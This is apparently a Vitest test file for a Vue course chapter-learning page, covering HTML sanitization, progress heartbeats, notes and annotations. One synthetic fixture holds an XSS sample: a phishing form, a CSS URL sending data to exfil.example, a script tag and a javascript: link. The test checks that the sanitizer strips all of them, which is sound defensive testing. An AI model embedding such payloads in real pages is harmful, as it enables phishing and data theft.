import { describe, expect, it, vi, beforeEach, afterEach } from 'vitest'
import { mount, flushPromises } from '@vue/test-utils'
import { reactive } from 'vue'

/**
 * 沉浸式章节学习页（ChapterLearnView）：深色顶栏 + 任务点正文流 + 右栏（目录 / 讨论 / 笔记 / 标注）。
 * 钉住的是对外行为：
 * ① 图文正文只经 utils/sanitize 渲染（P-12 处置清单 F-1，位点 2026-12-05 从目录页迁到这里）；
 * ② 完成判定在服务端——前端只按真实经过的时间发心跳，接口回写后才更新完成态；
 * ③ 教师 / 管理员进来是只读预览，不产生学习数据，也看不到学生私有的笔记与标注；
 * ④ 删除类操作先确认。
 */

const api = vi.hoisted(() => ({
  chapter: {
    getChapterItems: vi.fn(),
    getStudentOutline: vi.fn(),
    getTeacherOutline: vi.fn(),
    reportItemProgress: vi.fn(),
    listChapterAnnotations: vi.fn(),
    addChapterAnnotation: vi.fn(),
    deleteChapterAnnotation: vi.fn(),
  },
  note: {
    getNotes: vi.fn(),
    createNote: vi.fn(),
    updateNote: vi.fn(),
    deleteNote: vi.fn(),
    setNoteFavorite: vi.fn(),
  },
  push: vi.fn(),
  toast: vi.fn(),
  state: { role: 'student' as string },
}))

vi.mock('vue-router', () => ({
  useRoute: () => route,
  useRouter: () => ({ push: api.push }),
}))
vi.mock('@/features/course/api/chapter', () => ({ default: api.chapter }))
vi.mock('@/features/learning/api/note', () => ({ default: api.note }))
vi.mock('../../../design/composables/ui', async () => {
  const { toRef } = await import('vue')
  return { useUi: () => ({ role: toRef(api.state, 'role'), toast: api.toast }) }
})
vi.mock('../../../design/composables/useRoot', () => ({ useRoot: vi.fn() }))
vi.mock('../../../design/composables/confirm', () => ({ confirmWith: vi.fn() }))

import ChapterLearnView from '../views/ChapterLearnView.vue'
import { confirmWith } from '../../../design/composables/confirm'

const COURSE_ID = 4007
const CHAPTER_ID = 6101

const route = reactive({ params: { courseId: String(COURSE_ID), chapterId: String(CHAPTER_ID) } })

/** 与 P-12 处置时同构的污染样本（合成字符串，不是真实课件） */
const POLLUTED =
  '<p class="lead">正常正文</p>' +
  '<form action="https://phishing.example/login"><input name="password"></form>' +
  '<div style="background:url(https://exfil.example/collect?d=secret)">外带</div>' +
  '<script>alert(1)</script>' +
  '<a href="javascript:alert(2)">点我</a>'

const items = [
  {
    id: 101,
    chapterId: CHAPTER_ID,
    itemType: 'PAGE',
    title: '课程导学',
    content: POLLUTED,
    isTaskPoint: true,
    isPublished: true,
    completed: false,
    requiredValue: 60,
  },
  {
    id: 102,
    chapterId: CHAPTER_ID,
    itemType: 'VIDEO',
    title: '概述视频',
    isTaskPoint: true,
    isPublished: true,
    completed: false,
    requiredValue: 90,
    resourceId: 31,
    fileName: 'intro.mp4',
    fileType: 'video/mp4',
  },
  {
    id: 103,
    chapterId: CHAPTER_ID,
    itemType: 'QUIZ',
    title: '章节测验',
    isTaskPoint: true,
    isPublished: true,
    completed: true,
    questionCount: 10,
  },
  {
    id: 104,
    chapterId: CHAPTER_ID,
    itemType: 'ASSIGNMENT',
    title: '实验一',
    isTaskPoint: true,
    isPublished: true,
    completed: false,
    taskId: 55,
    taskTitle: '实验一',
    taskPublished: true,
  },
]

const chapterPayload = {
  data: {
    chapter: { id: CHAPTER_ID, title: '第一章 绪论', isPublished: true },
    items,
    prevChapterId: null,
    nextChapterId: 6102,
    studentCount: 5,
  },
}
const outline = {
  data: {
    courseId: COURSE_ID,
    taskPointTotal: 4,
    taskPointDone: 1,
    completionPercent: 25,
    chapters: [
      {
        id: CHAPTER_ID,
        title: '第一章 绪论',
        isPublished: true,
        taskPointTotal: 4,
        taskPointDone: 1,
        items: [],
        children: [],
      },
      {
        id: 6102,
        title: '第二章 协议分层',
        isPublished: true,
        taskPointTotal: 2,
        taskPointDone: 0,
        items: [],
        children: [],
      },
    ],
  },
}

const stubs = {
  Modal: {
    props: ['open', 'title'],
    template: '<div v-if="open" class="modal-stub"><slot /><slot name="footer" /></div>',
  },
  Toasts: true,
  ConfirmHost: true,
  ResourceEmbed: { props: ['resource', 'active'], template: '<div class="embed-stub"></div>' },
  ChapterQuizBlock: {
    props: ['courseId', 'item', 'role'],
    template: '<div class="quiz-stub"></div>',
  },
  DiscussionTab: {
    name: 'DiscussionTab',
    props: { courseId: Number, chapterId: Number, role: String, compact: Boolean },
    template: '<div class="discussion-stub"></div>',
  },
}

function mountView() {
  // 必须挂到 document：划线选区靠浏览器的 Selection 接受 Range，
  // jsdom 下游离树里的 Range 不会被 Selection 接受，选区能力就测不出来。
  const host = document.createElement('div')
  document.body.appendChild(host)
  return mount(ChapterLearnView, { props: {}, global: { stubs }, attachTo: host })
}

const findButton = (wrapper: ReturnType<typeof mount>, label: string) =>
  wrapper.findAll('button').find((node) => node.text().includes(label))

const textOf = (wrapper: ReturnType<typeof mount>, selector: string) =>
  wrapper.find(selector).exists() ? wrapper.find(selector).text() : ''

beforeEach(() => {
  vi.clearAllMocks()
  api.state.role = 'student'
  api.push.mockResolvedValue(undefined)
  // 只伪造定时器与时钟：flushPromises 依赖真实的 setImmediate
  vi.useFakeTimers({ toFake: ['setInterval', 'clearInterval', 'Date'] })
  Object.defineProperty(document, 'visibilityState', { value: 'visible', configurable: true })
  // jsdom 没有布局：让滚动落点成为空操作
  window.HTMLElement.prototype.scrollIntoView = vi.fn()
  api.chapter.getChapterItems.mockResolvedValue(chapterPayload)
  api.chapter.getStudentOutline.mockResolvedValue(outline)
  api.chapter.getTeacherOutline.mockResolvedValue(outline)
  api.chapter.reportItemProgress.mockResolvedValue({ data: { itemId: 101, completed: false } })
  api.chapter.listChapterAnnotations.mockResolvedValue({ data: [] })
  api.chapter.addChapterAnnotation.mockResolvedValue({
    data: {
      id: 501,
      itemId: 101,
      quote: '正常正文',
      prefix: null,
      suffix: null,
      note: null,
      color: 'yellow',
    },
  })
  api.chapter.deleteChapterAnnotation.mockResolvedValue({ data: null })
  api.note.getNotes.mockResolvedValue({ data: [] })
  api.note.createNote.mockResolvedValue({ data: {} })
  api.note.updateNote.mockResolvedValue({ data: {} })
  api.note.deleteNote.mockResolvedValue({ data: null })
  api.note.setNoteFavorite.mockResolvedValue({ data: {} })
  vi.mocked(confirmWith).mockResolvedValue(true)
  window.getSelection()?.removeAllRanges()
})

afterEach(() => {
  vi.useRealTimers()
  // 宿主节点与组件一起清掉，避免残留节点被后续用例的查询捞到
  document.body.innerHTML = ''
})

describe('章节学习页 · 结构与净化', () => {
  it('挂载读本章任务点与课程大纲，画标题、完成度、任务点块与翻页', async () => {
    const wrapper = mountView()
    await flushPromises()

    expect(api.chapter.getChapterItems).toHaveBeenCalledWith(CHAPTER_ID)
    expect(api.chapter.getStudentOutline).toHaveBeenCalledWith(COURSE_ID)
    expect(textOf(wrapper, '.learn-title')).toBe('第一章 绪论')
    expect(textOf(wrapper, '.learn-progress-text')).toBe('已完成任务点 1/4')
    expect(wrapper.findAll('.learn-block')).toHaveLength(4)
    expect(wrapper.findAll('.learn-block h2').map((node) => node.text())).toEqual([
      '课程导学',
      '概述视频',
      '章节测验',
      '实验一',
    ])
    // 完成态来自服务端：只有测验那块标「已完成」
    expect(wrapper.findAll('.learn-block .chip').map((node) => node.text())).toEqual([
      '任务点未完成',
      '任务点未完成',
      '任务点已完成',
      '任务点未完成',
    ])
    // 右栏目录列出本章任务点与全部章节
    expect(wrapper.findAll('.toc-title').map((node) => node.text())).toContain('第一章 绪论')
    expect(wrapper.findAll('.toc-number').map((node) => node.text())).toEqual(['1', '2'])
    wrapper.unmount()
  })

  it('图文正文按 sanitize 档位渲染：表单／内联样式／脚本／伪协议一律不进 DOM，正文与 class 保留', async () => {
    const wrapper = mountView()
    await flushPromises()

    const html = wrapper.find('.learn-html').html()
    expect(html).toContain('正常正文')
    expect(html).toContain('class="lead"')
    expect(html).not.toContain('<form')
    expect(html).not.toContain('phishing.example')
    expect(html).not.toContain('<input')
    expect(html).not.toContain('style=')
    expect(html).not.toContain('exfil.example')
    expect(html).not.toContain('<script')
    expect(html).not.toContain('javascript:')
    wrapper.unmount()
  })

  it('视频 / 测验 / 作业各按类型渲染，作业入口在新标签打开', async () => {
    const wrapper = mountView()
    await flushPromises()

    const video = wrapper.find('.learn-video')
    expect(video.exists()).toBe(true)
    expect(video.attributes('src')).toBe('/api/resources/31/preview')
    expect(wrapper.find('.quiz-stub').exists()).toBe(true)

    const link = wrapper.find('.learn-assignment a')
    expect(link.attributes('href')).toBe('/assignment/55')
    expect(link.attributes('target')).toBe('_blank')
    expect(link.attributes('rel')).toBe('noopener noreferrer')
    expect(link.text()).toBe('去完成')
    wrapper.unmount()
  })

  it('视频 / 文档任务点的资料被移除时给出明确提示，不留空白块', async () => {
    api.chapter.getChapterItems.mockResolvedValue({
      data: {
        ...chapterPayload.data,
        items: [
          {
            id: 102,
            chapterId: CHAPTER_ID,
            itemType: 'VIDEO',
            title: '失效视频',
            isTaskPoint: true,
            resourceId: null,
          },
          {
            id: 104,
            chapterId: CHAPTER_ID,
            itemType: 'DOCUMENT',
            title: '失效文档',
            isTaskPoint: false,
            resourceId: null,
          },
        ],
      },
    })
    const wrapper = mountView()
    await flushPromises()
    expect(wrapper.findAll('.learn-missing').map((node) => node.text())).toEqual([
      '视频资料已被移除或格式不支持播放',
      '文档资料已被移除',
    ])
    expect(wrapper.find('.learn-video').exists()).toBe(false)
    expect(wrapper.find('.embed-stub').exists()).toBe(false)
    wrapper.unmount()
  })

  it('本章没有任务点时给出空态', async () => {
    api.chapter.getChapterItems.mockResolvedValue({
      data: {
        chapter: { id: CHAPTER_ID, title: '空章' },
        items: [],
        prevChapterId: null,
        nextChapterId: null,
      },
    })
    const wrapper = mountView()
    await flushPromises()
    expect(textOf(wrapper, '.learn-main')).toContain('本章暂无学习内容')
    wrapper.unmount()
  })
})

describe('章节学习页 · 进度心跳（完成判定在服务端）', () => {
  it('学生每 15 秒给当前图文块发一次停留心跳，单次上报不超过间隔时长', async () => {
    const wrapper = mountView()
    await flushPromises()
    expect(api.chapter.reportItemProgress).not.toHaveBeenCalled()

    await vi.advanceTimersByTimeAsync(15000)
    await flushPromises()
    expect(api.chapter.reportItemProgress).toHaveBeenCalledTimes(1)
    expect(api.chapter.reportItemProgress).toHaveBeenLastCalledWith(COURSE_ID, 101, {
      dwellSeconds: 15,
    })

    // 一次走完 40 秒（跨两个心跳点）：每次仍只报 15 秒，不把间隔外的时长一次补上
    await vi.advanceTimersByTimeAsync(40000)
    await flushPromises()
    expect(api.chapter.reportItemProgress).toHaveBeenCalledTimes(3)
    const reported = api.chapter.reportItemProgress.mock.calls.map(
      (call) => (call[2] as { dwellSeconds: number }).dwellSeconds,
    )
    expect(reported).toEqual([15, 15, 15])
    // 完成态仍以服务端回写为准：接口没说完成，页面就不标完成
    expect(wrapper.findAll('.learn-block .chip')[0].text()).toBe('任务点未完成')
    wrapper.unmount()
  })

  it('接口回写完成后，任务点块与顶栏完成度跟着更新', async () => {
    api.chapter.reportItemProgress.mockResolvedValue({
      data: { itemId: 101, completed: true, dwellSeconds: 60 },
    })
    const wrapper = mountView()
    await flushPromises()

    await vi.advanceTimersByTimeAsync(15000)
    await flushPromises()
    expect(wrapper.findAll('.learn-block .chip')[0].text()).toBe('任务点已完成')
    expect(textOf(wrapper, '.learn-progress-text')).toBe('已完成任务点 2/4')
    wrapper.unmount()
  })

  it('心跳失败静默：不弹提示、不改完成态（下一次心跳会补上）', async () => {
    api.chapter.reportItemProgress.mockRejectedValue(new Error('502'))
    const wrapper = mountView()
    await flushPromises()

    await vi.advanceTimersByTimeAsync(15000)
    await flushPromises()
    expect(api.chapter.reportItemProgress).toHaveBeenCalledTimes(1)
    expect(api.toast).not.toHaveBeenCalled()
    expect(wrapper.findAll('.learn-block .chip')[0].text()).toBe('任务点未完成')
    wrapper.unmount()
  })

  it('视频按播放进度上报：位置取整、带总时长与倍速，播完那一次标 ended', async () => {
    const wrapper = mountView()
    await flushPromises()

    const video = wrapper.find('.learn-video').element as HTMLVideoElement
    Object.defineProperty(video, 'duration', { value: 300, configurable: true })
    Object.defineProperty(video, 'currentTime', { value: 61.8, configurable: true })
    video.playbackRate = 1.5

    await wrapper.find('.learn-video').trigger('timeupdate')
    expect(api.chapter.reportItemProgress).toHaveBeenLastCalledWith(COURSE_ID, 102, {
      position: 62,
      totalDuration: 300,
      playbackSpeed: 1.5,
      ended: false,
    })

    await wrapper.find('.learn-video').trigger('ended')
    expect(api.chapter.reportItemProgress).toHaveBeenLastCalledWith(COURSE_ID, 102, {
      position: 62,
      totalDuration: 300,
      playbackSpeed: 1.5,
      ended: true,
    })
    wrapper.unmount()
  })

  it('视频续播：有上次播放位置时从那里开始，不超出片尾', async () => {
    api.chapter.getChapterItems.mockResolvedValue({
      data: {
        ...chapterPayload.data,
        items: [{ ...items[1], lastPosition: 299.4, totalDuration: 300 }],
      },
    })
    const wrapper = mountView()
    await flushPromises()

    const video = wrapper.find('.learn-video').element as HTMLVideoElement
    Object.defineProperty(video, 'duration', { value: 300, configurable: true })
    await wrapper.find('.learn-video').trigger('loadedmetadata')
    expect(video.currentTime).toBe(298)
    wrapper.unmount()
  })

  it('页面切到后台时不累计停留，回到前台从头计时', async () => {
    const wrapper = mountView()
    await flushPromises()

    Object.defineProperty(document, 'visibilityState', { value: 'hidden', configurable: true })
    document.dispatchEvent(new Event('visibilitychange'))
    await vi.advanceTimersByTimeAsync(60000)
    await flushPromises()
    expect(api.chapter.reportItemProgress).not.toHaveBeenCalled()

    Object.defineProperty(document, 'visibilityState', { value: 'visible', configurable: true })
    document.dispatchEvent(new Event('visibilitychange'))
    await vi.advanceTimersByTimeAsync(15000)
    await flushPromises()
    expect(api.chapter.reportItemProgress).toHaveBeenCalledTimes(1)
    expect(api.chapter.reportItemProgress.mock.calls[0][2]).toEqual({ dwellSeconds: 15 })
    wrapper.unmount()
  })

  it('教师 / 管理员进来是只读预览：不发心跳、不读学生接口、看不到笔记与标注栏', async () => {
    api.state.role = 'teacher'
    const wrapper = mountView()
    await flushPromises()

    expect(api.chapter.getTeacherOutline).toHaveBeenCalledWith(COURSE_ID)
    expect(api.chapter.getStudentOutline).not.toHaveBeenCalled()
    expect(api.note.getNotes).not.toHaveBeenCalled()
    expect(api.chapter.listChapterAnnotations).not.toHaveBeenCalled()

    await vi.advanceTimersByTimeAsync(60000)
    await flushPromises()
    expect(api.chapter.reportItemProgress).not.toHaveBeenCalled()
    wrapper.find('.learn-video').trigger('timeupdate')
    await flushPromises()
    expect(api.chapter.reportItemProgress).not.toHaveBeenCalled()

    // 目录已上移为常驻左栏，右栏只剩互动页签
    expect(wrapper.findAll('.learn-rail-tabs [role="tab"]').map((node) => node.text())).toEqual([
      '讨论',
    ])
    // 目录在左栏独立渲染
    expect(wrapper.findAll('.learn-toc .toc-row').length).toBeGreaterThan(0)
    expect(wrapper.find('.learn-note-btn').exists()).toBe(false)
    expect(wrapper.find('.learn-assignment a').exists()).toBe(false)
    expect(textOf(wrapper, '.learn-assignment')).toContain('未提交')
    wrapper.unmount()
  })
})

describe('章节学习页 · 笔记', () => {
  it('点「写笔记」切到笔记栏并挂到该任务点；保存走 createNote，列表立即出现', async () => {
    api.note.createNote.mockResolvedValue({
      data: {
        id: 2,
        itemId: 101,
        title: '三次握手',
        content: '三次握手用于同步序号',
        isFavorite: 0,
      },
    })
    const wrapper = mountView()
    await flushPromises()
    await wrapper
      .findAll('.learn-rail-tabs [role="tab"]')
      .find((tab) => tab.text().includes('笔记'))
      ?.trigger('click')
    expect(textOf(wrapper, '.learn-rail-body')).toContain('还没有笔记')

    await wrapper.findAll('.learn-note-btn')[0].trigger('click')
    // 三栏重构后右栏在宽屏常驻：点「写笔记」切到笔记页签，不再是「打开抽屉」
    expect(wrapper.find('.learn-note-form').exists()).toBe(true)
    await wrapper.find('.learn-note-form input[type="text"]').setValue('三次握手')
    await wrapper.find('.learn-note-form textarea').setValue('三次握手用于同步序号')
    await wrapper.find('.learn-note-form').trigger('submit')
    await flushPromises()

    expect(api.note.createNote).toHaveBeenCalledWith({
      courseId: COURSE_ID,
      chapterId: CHAPTER_ID,
      itemId: 101,
      title: '三次握手',
      content: '三次握手用于同步序号',
    })
    expect(wrapper.findAll('.learn-note')).toHaveLength(1)
    expect(textOf(wrapper, '.learn-note-list')).toContain('三次握手')
    // 保存后表单清空
    expect((wrapper.find('.learn-note-form textarea').element as HTMLTextAreaElement).value).toBe(
      '',
    )
    wrapper.unmount()
  })

  it('空内容不提交；保存失败给出可重试的错误且不丢输入', async () => {
    const wrapper = mountView()
    await flushPromises()
    await wrapper.findAll('.learn-note-btn')[0].trigger('click')
    await wrapper.find('.learn-note-form').trigger('submit')
    expect(api.note.createNote).not.toHaveBeenCalled()
    expect(textOf(wrapper, '.learn-note-form')).toContain('请填写笔记内容')

    api.note.createNote.mockRejectedValueOnce(new Error('502'))
    await wrapper.find('.learn-note-form textarea').setValue('需要保留的内容')
    await wrapper.find('.learn-note-form').trigger('submit')
    await flushPromises()
    expect(textOf(wrapper, '.learn-note-form')).toContain('笔记保存失败')
    expect((wrapper.find('.learn-note-form textarea').element as HTMLTextAreaElement).value).toBe(
      '需要保留的内容',
    )
    wrapper.unmount()
  })

  it('编辑已有笔记走 updateNote 并带 id；收藏走独立的 PATCH', async () => {
    api.note.getNotes.mockResolvedValue({
      data: [
        { id: 7, itemId: 101, title: '旧标题', content: '旧内容', isFavorite: 0 },
        { id: 8, itemId: null, title: '章级', content: '没有任务点', isFavorite: 1 },
      ],
    })
    api.note.updateNote.mockResolvedValue({
      data: { id: 7, itemId: 101, title: '新标题', content: '新内容', isFavorite: 0 },
    })
    const wrapper = mountView()
    await flushPromises()
    await wrapper
      .findAll('.learn-rail-tabs [role="tab"]')
      .find((tab) => tab.text().includes('笔记'))
      ?.trigger('click')
    expect(wrapper.findAll('.learn-note')).toHaveLength(2)

    await wrapper.findAll('.learn-note')[0].find('.learn-note-foot button').trigger('click')
    await wrapper.find('.learn-note-form textarea').setValue('新内容')
    await wrapper.find('.learn-note-form').trigger('submit')
    await flushPromises()
    expect(api.note.updateNote).toHaveBeenCalledWith(7, {
      courseId: COURSE_ID,
      chapterId: CHAPTER_ID,
      itemId: 101,
      title: '旧标题',
      content: '新内容',
      id: 7,
    })
    expect(textOf(wrapper, '.learn-note-list')).toContain('新内容')

    await wrapper.findAll('.learn-note')[0].findAll('.learn-note-foot button')[1].trigger('click')
    await flushPromises()
    expect(api.note.setNoteFavorite).toHaveBeenCalledWith(7, true)
    expect(wrapper.findAll('.learn-note')[0].text()).toContain('取消收藏')
    wrapper.unmount()
  })

  it('删除笔记先确认：取消则不调接口，确认后才删除', async () => {
    api.note.getNotes.mockResolvedValue({
      data: [{ id: 7, itemId: 101, title: '笔记', content: '内容', isFavorite: 0 }],
    })
    const wrapper = mountView()
    await flushPromises()
    await wrapper
      .findAll('.learn-rail-tabs [role="tab"]')
      .find((tab) => tab.text().includes('笔记'))
      ?.trigger('click')
    const removeButton = () => wrapper.find('.learn-note').findAll('.learn-note-foot button')[2]

    vi.mocked(confirmWith).mockResolvedValueOnce(false)
    await removeButton().trigger('click')
    await flushPromises()
    expect(confirmWith).toHaveBeenLastCalledWith('删除后不可恢复。', '删除这条笔记？', {
      danger: true,
      confirmButtonText: '删除',
    })
    expect(api.note.deleteNote).not.toHaveBeenCalled()
    expect(wrapper.findAll('.learn-note')).toHaveLength(1)

    await removeButton().trigger('click')
    await flushPromises()
    expect(api.note.deleteNote).toHaveBeenCalledWith(7)
    expect(wrapper.findAll('.learn-note')).toHaveLength(0)
    wrapper.unmount()
  })
})

describe('章节学习页 · 标注', () => {
  /** 在第一块正文里选中「正常正文」并松开鼠标 */
  async function selectLeadText(wrapper: ReturnType<typeof mount>) {
    const textNode = wrapper.find('.learn-html p').element.firstChild as Text
    const range = document.createRange()
    range.setStart(textNode, 0)
    range.setEnd(textNode, 4)
    const selection = window.getSelection()
    selection?.removeAllRanges()
    selection?.addRange(range)
    await wrapper.find('.learn-content').trigger('mouseup', { button: 0 })
    return range
  }

  it('已有标注加载后画成高亮；点高亮跳到标注栏', async () => {
    api.chapter.listChapterAnnotations.mockResolvedValue({
      data: [
        {
          id: 501,
          itemId: 101,
          quote: '正常正文',
          prefix: null,
          suffix: null,
          note: '重点',
          color: 'yellow',
        },
      ],
    })
    const wrapper = mountView()
    await flushPromises()

    const mark = wrapper.find('.learn-html mark.learn-annotation-mark')
    expect(mark.exists()).toBe(true)
    expect(mark.attributes('data-annotation-id')).toBe('501')
    expect(mark.text()).toBe('正常正文')

    await mark.trigger('click')
    // 三栏重构后右栏在宽屏常驻：点高亮切到标注页签
    expect(wrapper.findAll('.learn-mark')).toHaveLength(1)
    expect(textOf(wrapper, '.learn-mark')).toContain('重点')
    wrapper.unmount()
  })

  it('划词后出现标注工具条；点颜色即保存，正文立即高亮', async () => {
    api.chapter.addChapterAnnotation.mockResolvedValue({
      data: {
        id: 502,
        itemId: 101,
        quote: '正常正文',
        prefix: null,
        suffix: '外带点我',
        note: null,
        color: 'green',
      },
    })
    const wrapper = mountView()
    await flushPromises()
    expect(wrapper.find('.learn-annot-bar').exists()).toBe(false)

    await selectLeadText(wrapper)
    expect(wrapper.find('.learn-annot-bar').exists()).toBe(true)

    // 四个色块依次是 黄 / 绿 / 蓝 / 粉
    await wrapper.findAll('.learn-annot-swatch')[1].trigger('click')
    await flushPromises()

    expect(api.chapter.addChapterAnnotation).toHaveBeenCalledWith(COURSE_ID, 101, {
      quote: '正常正文',
      color: 'green',
      suffix: '外带点我',
    })
    const mark = wrapper.find('.learn-html mark.learn-annotation-mark')
    expect(mark.exists()).toBe(true)
    expect(mark.attributes('data-color')).toBe('green')
    // 保存后工具条收起
    expect(wrapper.find('.learn-annot-bar').exists()).toBe(false)
    wrapper.unmount()
  })

  it('「写批注」可先选颜色再保存，批注随标注一起提交', async () => {
    api.chapter.addChapterAnnotation.mockResolvedValue({
      data: {
        id: 503,
        itemId: 101,
        quote: '正常正文',
        prefix: null,
        suffix: null,
        note: '记住这个',
        color: 'blue',
      },
    })
    const wrapper = mountView()
    await flushPromises()
    await selectLeadText(wrapper)
    await findButton(wrapper, '写批注')?.trigger('click')
    await flushPromises()

    const palette = wrapper.findAll('.modal-stub .learn-annot-swatch')
    expect(palette).toHaveLength(4)
    await palette[2].trigger('click')
    await wrapper.find('.modal-stub textarea').setValue('记住这个')
    await findButton(wrapper, '保存')?.trigger('click')
    await flushPromises()

    expect(api.chapter.addChapterAnnotation).toHaveBeenCalledWith(COURSE_ID, 101, {
      quote: '正常正文',
      suffix: '外带点我',
      color: 'blue',
      note: '记住这个',
    })
    wrapper.unmount()
  })

  it('没划中正文（选区在外）不出工具条；标注保存失败保留工具条可重试', async () => {
    const wrapper = mountView()
    await flushPromises()

    // 选区落在顶栏标题上：不属于任何图文块
    const titleNode = wrapper.find('.learn-title').element.firstChild as Text
    const outside = document.createRange()
    outside.selectNodeContents(titleNode)
    const selection = window.getSelection()
    selection?.removeAllRanges()
    selection?.addRange(outside)
    await wrapper.find('.learn-content').trigger('mouseup', { button: 0 })
    expect(wrapper.find('.learn-annot-bar').exists()).toBe(false)

    api.chapter.addChapterAnnotation.mockRejectedValueOnce(new Error('502'))
    await selectLeadText(wrapper)
    await findButton(wrapper, '写批注')?.trigger('click')
    await findButton(wrapper, '保存')?.trigger('click')
    await flushPromises()
    expect(wrapper.find('.modal-stub').text()).toContain('标注保存失败')
    expect(wrapper.find('.learn-annot-bar').exists()).toBe(true)
    wrapper.unmount()
  })

  it('删除纯划线直接删；带批注的先确认', async () => {
    api.chapter.listChapterAnnotations.mockResolvedValue({
      data: [
        {
          id: 501,
          itemId: 101,
          quote: '正常正文',
          prefix: null,
          suffix: null,
          note: null,
          color: 'yellow',
        },
        {
          id: 502,
          itemId: 101,
          quote: '正文',
          prefix: '正常',
          suffix: null,
          note: '带批注',
          color: 'green',
        },
      ],
    })
    const wrapper = mountView()
    await flushPromises()
    await wrapper
      .findAll('.learn-rail-tabs [role="tab"]')
      .find((tab) => tab.text().includes('标注'))
      ?.trigger('click')
    expect(wrapper.findAll('.learn-mark')).toHaveLength(2)
    const removeButton = (index: number) =>
      wrapper.findAll('.learn-mark')[index].find('.learn-note-foot button')

    vi.mocked(confirmWith).mockClear()
    await removeButton(0).trigger('click')
    await flushPromises()
    expect(api.chapter.deleteChapterAnnotation).toHaveBeenCalledWith(COURSE_ID, 501)
    expect(confirmWith).not.toHaveBeenCalled()

    vi.mocked(confirmWith).mockResolvedValueOnce(false)
    await removeButton(0).trigger('click')
    await flushPromises()
    expect(confirmWith).toHaveBeenCalledTimes(1)
    expect(Object.keys(api.chapter)).not.toContain('deleteChapterAnnotations')
    expect(api.chapter.deleteChapterAnnotation).toHaveBeenCalledTimes(1)
    expect(wrapper.findAll('.learn-mark')).toHaveLength(1)
    wrapper.unmount()
  })
})

describe('章节学习页 · 跳转与失败态', () => {
  it('上一节 / 下一节 / 返回课程 / 问 AI 各到对应位置；没有上一节时按钮禁用', async () => {
    const wrapper = mountView()
    await flushPromises()

    const [prev, next] = wrapper.findAll('.learn-pager button')
    expect(prev.attributes('disabled')).toBeDefined()
    expect(next.attributes('disabled')).toBeUndefined()
    await next.trigger('click')
    expect(api.push).toHaveBeenLastCalledWith(`/learn/${COURSE_ID}/6102`)

    await wrapper.find('.learn-back').trigger('click')
    expect(api.push).toHaveBeenLastCalledWith(`/student/courses/${COURSE_ID}/chapters`)

    api.push.mockClear()
    await wrapper.find('.learn-ask').trigger('click')
    expect(api.push).toHaveBeenCalledTimes(1)
    // AI 入口按项目约定传路由对象（path + query），不是拼接字符串
    const aiTarget = api.push.mock.calls[0][0] as { path: string; query: Record<string, string> }
    expect(aiTarget.path).toBe(`/student/courses/${COURSE_ID}/ai`)
    expect(aiTarget.query.chapter).toBe(String(CHAPTER_ID))

    // 右栏目录：点任务点滚到该块，点章节进到那一章（按标题找，不钉行序）
    const tocRow = (title: string) =>
      wrapper.findAll('.toc-row').find((row) => row.text().includes(title))
    api.push.mockClear()
    await tocRow('课程导学')?.trigger('click')
    expect(window.HTMLElement.prototype.scrollIntoView).toHaveBeenCalled()
    expect(api.push).not.toHaveBeenCalled()
    await tocRow('协议分层')?.trigger('click')
    expect(api.push).toHaveBeenLastCalledWith(`/learn/${COURSE_ID}/6102`)
    wrapper.unmount()
  })

  it('右栏「讨论」内嵌本章讨论（compact + 锁定本章）', async () => {
    const wrapper = mountView()
    await flushPromises()
    await wrapper
      .findAll('.learn-rail-tabs [role="tab"]')
      .find((tab) => tab.text().includes('讨论'))
      ?.trigger('click')

    const stub = wrapper.findComponent({ name: 'DiscussionTab' })
    expect(stub.exists()).toBe(true)
    expect(stub.props()).toMatchObject({
      courseId: COURSE_ID,
      chapterId: CHAPTER_ID,
      compact: true,
      role: 'student',
    })
    wrapper.unmount()
  })

  it('章节加载失败给失败态与重试；无权访问时说明原因', async () => {
    api.chapter.getChapterItems.mockRejectedValueOnce({ response: { status: 403 } })
    const wrapper = mountView()
    await flushPromises()
    expect(textOf(wrapper, '[role="alert"]')).toContain('你尚未加入该课程，或本章尚未发布')
    expect(wrapper.find('.learn-block').exists()).toBe(false)

    api.chapter.getChapterItems.mockRejectedValueOnce(new Error('500'))
    await findButton(wrapper, '重试')?.trigger('click')
    await flushPromises()
    expect(textOf(wrapper, '[role="alert"]')).toContain('章节加载失败')

    await findButton(wrapper, '重试')?.trigger('click')
    await flushPromises()
    expect(wrapper.find('[role="alert"]').exists()).toBe(false)
    expect(wrapper.findAll('.learn-block')).toHaveLength(4)
    wrapper.unmount()
  })
})
